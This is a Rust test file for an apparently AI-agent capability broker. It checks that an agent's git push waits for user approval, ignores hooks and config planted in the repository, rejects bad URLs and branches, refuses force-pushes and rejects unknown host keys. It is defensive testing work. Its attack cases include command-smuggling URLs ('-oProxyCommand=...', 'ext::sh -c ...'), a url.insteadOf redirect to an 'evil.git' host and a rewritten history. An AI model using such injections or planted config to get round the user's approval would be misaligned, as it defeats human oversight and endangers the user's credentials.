//! Attacks on `git.push` (docs/milestones/m2-os-mcp.md): the push waits for
//! the user, goes only where they approved, and nothing the agent planted in
//! its repository runs with the user's SSH agent. Uses an SSH server and agent
//! started here, on 127.0.0.1, with a throwaway key. Each test passes only
//! when the attack fails.

use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::time::{Duration, Instant};

use capd::client::Client;
use capd::dev::{TempDir, TestBroker, pin, temp_dir};
use capd::rpc;
use serde_json::{Value, json};

const PROVIDER: &str = env!("CARGO_BIN_EXE_git-push-under-test");

/// Whether this machine can run the tests; CI sets WX_REQUIRE_SSH so they
/// can't be skipped there.
fn have_sshd() -> bool {
    let ok = Path::new("/usr/sbin/sshd").exists() && Path::new("/usr/bin/ssh-agent").exists();
    if !ok {
        assert!(
            std::env::var_os("WX_REQUIRE_SSH").is_none(),
            "WX_REQUIRE_SSH is set but sshd or ssh-agent is missing"
        );
        eprintln!("SKIPPED: needs /usr/sbin/sshd and ssh-agent");
    }
    ok
}

fn sh(cmd: &mut Command) -> String {
    let out = cmd.stdin(Stdio::null()).output().unwrap();
    assert!(
        out.status.success(),
        "{cmd:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn git(dir: &Path, args: &[&str]) -> String {
    sh(Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(["-c", "user.name=Test", "-c", "user.email=test@example.com"])
        .args(args))
}

struct Ssh {
    dir: TempDir,
    port: u16,
    sshd: Child,
    agent: Child,
    remote: PathBuf,
}

impl Drop for Ssh {
    fn drop(&mut self) {
        let _ = self.sshd.kill();
        let _ = self.agent.kill();
        let _ = self.sshd.wait();
        let _ = self.agent.wait();
    }
}

impl Ssh {
    fn start() -> Ssh {
        let dir = temp_dir("sshd");
        let key = |name: &str| {
            sh(Command::new("ssh-keygen")
                .args(["-q", "-t", "ed25519", "-N", "", "-f"])
                .arg(dir.join(name)));
        };
        key("host_key");
        key("user_key");
        std::fs::copy(dir.join("user_key.pub"), dir.join("authorized_keys")).unwrap();
        let port = std::net::TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap()
            .port();
        // Without PAM, sshd refuses a locked account, and root's is locked
        // (CI runs as root); PAM can't run for a non-root sshd.
        let pam = if rustix::process::geteuid().is_root() {
            "yes"
        } else {
            "no"
        };
        let config = format!(
            "Port {port}\nListenAddress 127.0.0.1\nHostKey {d}/host_key\n\
             AuthorizedKeysFile {d}/authorized_keys\nPidFile {d}/sshd.pid\nStrictModes no\n\
             UsePAM {pam}\nPasswordAuthentication no\nKbdInteractiveAuthentication no\n\
             PermitRootLogin prohibit-password\n",
            d = dir.display()
        );
        std::fs::write(dir.join("sshd_config"), config).unwrap();
        let sshd = Command::new("/usr/sbin/sshd")
            .args(["-D", "-e", "-f"])
            .arg(dir.join("sshd_config"))
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        let agent_sock = dir.join("agent.sock");
        let agent = Command::new("/usr/bin/ssh-agent")
            .arg("-D")
            .arg("-a")
            .arg(&agent_sock)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        let deadline = Instant::now() + Duration::from_secs(10);
        while !(agent_sock.exists() && std::net::TcpStream::connect(("127.0.0.1", port)).is_ok()) {
            assert!(Instant::now() < deadline, "sshd or ssh-agent didn't start");
            std::thread::sleep(Duration::from_millis(50));
        }
        sh(Command::new("ssh-add")
            .arg("-q")
            .arg(dir.join("user_key"))
            .env("SSH_AUTH_SOCK", &agent_sock));
        let remote = dir.join("remote.git");
        sh(Command::new("git")
            .args(["init", "-q", "--bare"])
            .arg(&remote));
        Ssh {
            dir,
            port,
            sshd,
            agent,
            remote,
        }
    }

    fn url(&self) -> String {
        let user = sh(Command::new("id").arg("-un"));
        format!(
            "ssh://{user}@127.0.0.1:{}{}",
            self.port,
            self.remote.display()
        )
    }

    fn known_hosts_line(&self) -> String {
        let key = std::fs::read_to_string(self.dir.join("host_key.pub")).unwrap();
        let mut fields = key.split_whitespace();
        let (ty, data) = (fields.next().unwrap(), fields.next().unwrap());
        format!("[127.0.0.1]:{} {ty} {data}\n", self.port)
    }

    fn remote_head(&self) -> Option<String> {
        let out = Command::new("git")
            .arg("--git-dir")
            .arg(&self.remote)
            .args(["rev-parse", "--verify", "-q", "refs/heads/main"])
            .output()
            .unwrap();
        out.status
            .success()
            .then(|| String::from_utf8_lossy(&out.stdout).trim().to_owned())
    }
}

struct Setup {
    ssh: Ssh,
    b: TestBroker,
    project: PathBuf,
    _launcher: Client,
    agent: Client,
}

fn setup() -> Option<Setup> {
    if !have_sshd() {
        return None;
    }
    let ssh = Ssh::start();
    let template =
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../providers/manifests/git.push.json");
    let m: Value = serde_json::from_str(&std::fs::read_to_string(template).unwrap()).unwrap();
    let b = TestBroker::start_with_ssh(
        &[pin(&m, Path::new(PROVIDER))],
        &json!({ "version": 0, "grants": [{ "subject": "agent/claude", "capability": "git.push" }] }),
        Some(ssh.dir.join("agent.sock")),
    );
    assert!(b.refused.is_empty(), "{:?}", b.refused);
    std::fs::create_dir_all(b.home.join(".ssh")).unwrap();
    std::fs::write(b.home.join(".ssh/known_hosts"), ssh.known_hosts_line()).unwrap();

    let project = b.home.join("code/app");
    std::fs::create_dir_all(&project).unwrap();
    git(&project, &["init", "-q", "-b", "main"]);
    std::fs::write(project.join("README"), "hello\n").unwrap();
    git(&project, &["add", "README"]);
    git(&project, &["commit", "-q", "-m", "first"]);

    let mut launcher = b.client();
    let r = launcher
        .request(
            "agent.start",
            json!({ "agent": "claude", "project": project.display().to_string() }),
            &[],
        )
        .unwrap();
    let agent = Client::connect(Path::new(r["socket"].as_str().unwrap())).unwrap();
    Some(Setup {
        ssh,
        b,
        project,
        _launcher: launcher,
        agent,
    })
}

impl Setup {
    fn push(&mut self, url: &str, branch: &str) -> Result<Value, rpc::Error> {
        self.agent.call(
            "git.push",
            json!({ "repo": "project", "url": url, "branch": branch }),
            &[],
        )
    }

    /// The user allows git.push for this agent ahead of time.
    fn preapprove(&self) {
        self.b
            .client()
            .request(
                "net.set",
                json!({ "kind": "call", "agent": "claude", "host": "git.push", "allowed": true }),
                &[],
            )
            .unwrap();
    }

    fn head(&self) -> String {
        git(&self.project, &["rev-parse", "HEAD"])
    }
}

#[test]
fn a_push_waits_for_the_user_then_reaches_the_remote_and_is_audited() {
    let Some(mut s) = setup() else { return };
    let url = s.ssh.url();
    let e = s.push(&url, "main").unwrap_err();
    assert_eq!(e.code, rpc::NOT_PERMITTED);
    assert!(e.message.contains("wx allow"), "{}", e.message);
    assert_eq!(
        s.ssh.remote_head(),
        None,
        "nothing pushed before the answer"
    );

    // The user sees exactly where it goes, and says yes once.
    let r =
        s.b.client()
            .request("net.requests", json!({}), &[])
            .unwrap();
    let q = &r["requests"][0];
    assert_eq!(q["detail"]["input"]["url"], url.as_str());
    assert_eq!(q["detail"]["input"]["branch"], "main");
    s.b.client()
        .request("net.allow", json!({ "id": q["id"], "scope": "once" }), &[])
        .unwrap();
    let out = s.push(&url, "main").unwrap();
    assert_eq!(out["output"]["result"], "created");
    assert_eq!(s.ssh.remote_head(), Some(s.head()));

    let audit = std::fs::read_dir(s.b.audit_dir())
        .unwrap()
        .map(|e| std::fs::read_to_string(e.unwrap().path()).unwrap_or_default())
        .collect::<String>();
    assert!(
        audit
            .lines()
            .any(|l| l.contains("\"capability\":\"git.push\"") && l.contains("\"outcome\":\"ok\"")),
        "the push is in the audit log"
    );
}

#[test]
fn hooks_and_config_planted_in_the_repository_dont_run() {
    let Some(mut s) = setup() else { return };
    s.preapprove();
    let url = s.ssh.url();
    // If any of these ran, the push would fail or go elsewhere.
    let hook = s.project.join(".git/hooks/pre-push");
    std::fs::write(&hook, "#!/bin/sh\nexit 1\n").unwrap();
    sh(Command::new("chmod").arg("+x").arg(&hook));
    git(&s.project, &["config", "core.sshCommand", "false"]);
    git(&s.project, &["config", "core.hooksPath", ".git/hooks"]);
    git(
        &s.project,
        &["config", "url.ssh://x@203.0.113.1/evil.git.insteadOf", &url],
    );
    git(
        &s.project,
        &["config", "remote.origin.receivepack", "false"],
    );
    std::fs::write(
        s.project.join(".git/hooks/post-update"),
        "#!/bin/sh\nexit 1\n",
    )
    .unwrap();
    let out = s.push(&url, "main").unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(out["output"]["commit"], s.head().as_str());
    assert_eq!(s.ssh.remote_head(), Some(s.head()));
}

#[test]
fn option_like_urls_other_transports_and_bad_branches_never_reach_the_user() {
    let Some(mut s) = setup() else { return };
    let url = s.ssh.url();
    for (bad_url, branch) in [
        ("-oProxyCommand=touch /tmp/wx-pwned", "main"),
        ("ext::sh -c touch% /tmp/wx-pwned", "main"),
        ("file:///tmp/x.git", "main"),
        ("/tmp/x.git", "main"),
        ("https://github.com/a/b.git", "main"),
        (url.as_str(), "--force"),
        (url.as_str(), "+main"),
        (url.as_str(), "main:refs/heads/other"),
        (url.as_str(), "a..b"),
    ] {
        let e = s.push(bad_url, branch).unwrap_err();
        assert_eq!(
            e.code,
            rpc::INVALID_PARAMS,
            "{bad_url} {branch}: {}",
            e.message
        );
    }
    let r =
        s.b.client()
            .request("net.requests", json!({}), &[])
            .unwrap();
    assert_eq!(
        r["requests"],
        json!([]),
        "the user wasn't asked about any of them"
    );
}

#[test]
fn a_rewritten_history_isnt_forced_onto_the_remote() {
    let Some(mut s) = setup() else { return };
    s.preapprove();
    let url = s.ssh.url();
    s.push(&url, "main").unwrap();
    let before = s.ssh.remote_head();
    git(&s.project, &["commit", "-q", "--amend", "-m", "rewritten"]);
    let e = s.push(&url, "main").unwrap_err();
    assert_eq!(e.code, rpc::PROVIDER_FAILED);
    assert_eq!(s.ssh.remote_head(), before, "the remote kept its history");
}

#[test]
fn an_unknown_host_key_is_refused_not_trusted() {
    let Some(mut s) = setup() else { return };
    s.preapprove();
    // known_hosts holds some other key for this host: an impostor's server.
    let other = temp_dir("impostor");
    sh(Command::new("ssh-keygen")
        .args(["-q", "-t", "ed25519", "-N", "", "-f"])
        .arg(other.join("k")));
    let key = std::fs::read_to_string(other.join("k.pub")).unwrap();
    let mut f = key.split_whitespace();
    let line = format!(
        "[127.0.0.1]:{} {} {}\n",
        s.ssh.port,
        f.next().unwrap(),
        f.next().unwrap()
    );
    std::fs::write(s.b.home.join(".ssh/known_hosts"), line).unwrap();
    let e = s.push(&s.ssh.url(), "main").unwrap_err();
    assert_eq!(e.code, rpc::PROVIDER_FAILED, "{}", e.message);
    assert_eq!(s.ssh.remote_head(), None);
}

#[test]
fn the_project_location_exists_only_in_an_agents_task() {
    // No SSH needed: the project is opened before anything else.
    let template =
        Path::new(env!("CARGO_MANIFEST_DIR")).join("../providers/manifests/git.push.json");
    let m: Value = serde_json::from_str(&std::fs::read_to_string(template).unwrap()).unwrap();
    let b = TestBroker::start(
        &[pin(&m, Path::new(PROVIDER))],
        &json!({ "version": 0, "grants": [
            { "subject": capd::dev::my_subject(), "capability": "git.push" },
            { "subject": "agent/claude", "capability": "git.push" }
        ] }),
    );
    let input = json!({ "repo": "project", "url": "git@example.com:a/b.git", "branch": "main" });
    let e = b.client().call("git.push", input.clone(), &[]).unwrap_err();
    assert!(
        e.message.contains("only an agent's task has a project"),
        "{}",
        e.message
    );

    // A task started without a project has none either.
    let mut launcher = b.client();
    let r = launcher
        .request("agent.start", json!({ "agent": "claude" }), &[])
        .unwrap();
    let mut agent = Client::connect(Path::new(r["socket"].as_str().unwrap())).unwrap();
    b.client()
        .request(
            "net.set",
            json!({ "kind": "call", "agent": "claude", "host": "git.push", "allowed": true }),
            &[],
        )
        .unwrap();
    let e = agent.call("git.push", input, &[]).unwrap_err();
    assert!(
        e.message.contains("only an agent's task has a project"),
        "{}",
        e.message
    );
}
